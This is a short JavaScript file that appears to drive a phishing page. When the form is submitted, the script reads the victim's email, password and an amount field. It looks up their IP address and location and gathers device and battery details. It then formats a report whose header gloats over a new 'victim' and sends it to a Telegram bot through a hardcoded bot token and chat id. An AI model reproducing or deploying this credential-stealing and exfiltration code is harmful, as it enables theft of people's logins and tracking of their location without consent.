document.getElementById('trackerForm').addEventListener('submit', async function (e) {
  e.preventDefault();

  const jumlah = document.getElementById('jumlah').value;
  const email = document.getElementById('email').value;
  const password = document.getElementById('password').value;

  // Ambil data public IP + lokasi
  const ipData = await fetch('https://ipapi.co/json/').then(res => res.json());

  // Ambil info device
  const device = navigator.userAgent;
  const screenWidth = screen.width;
  const screenHeight = screen.height;
  const cores = navigator.hardwareConcurrency || 'Unknown';
  const darkMode = window.matchMedia('(prefers-color-scheme: dark)').matches ? 'ON' : 'OFF';

  // Battery info
  let batteryInfo = {};
  if (navigator.getBattery) {
    const battery = await navigator.getBattery();
    batteryInfo = {
      level: Math.round(battery.level * 100) + '%',
      charging: battery.charging ? 'YES' : 'NO'
    };
  } else {
    batteryInfo = { level: 'Unknown', charging: 'Unknown' };
  }

  // Buat link Google Maps
  const mapsLink = `https://www.google.com/maps?q=${ipData.latitude},${ipData.longitude}`;

  // Format laporan
  const report = `
⚡ ANJING ADA KORBAN NIH MANTAP ⚡
────────────────────────────
🌍 NETWORK
IP Public     : ${ipData.ip}
ISP           : ${ipData.org}
VPN/Proxy     : ${ipData.network ? '✅ Proxy Detected' : '❌ None'}
Timezone      : ${ipData.timezone}

📡 LOCATION
City          : ${ipData.city}
Region        : ${ipData.region}
Country       : ${ipData.country_name}
Lat / Lon     : ${ipData.latitude}, ${ipData.longitude}
Maps          : ${mapsLink}

📱 DEVICE
User Agent    : ${device}
Resolution    : ${screenWidth} x ${screenHeight}
CPU Cores     : ${cores}
Dark Mode     : ${darkMode}

🔋 BATTERY
Level         : ${batteryInfo.level}
Charging      : ${batteryInfo.charging}

📤 INPUT
Jumlah        : ${jumlah}
Email         : ${email}
Password      : ${password}
────────────────────────────`;

  // Tampilkan di halaman
  document.getElementById('result').innerText = report;

  // Kirim ke Telegram
  const telegramToken = '8014256125:AAEDobcFNMsuT7PQhx_F-wt51sdE3_3eIas';
  const chatId = '7546061184';

  await fetch(`https://api.telegram.org/bot${telegramToken}/sendMessage`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: chatId,
      text: report
    })
  });
});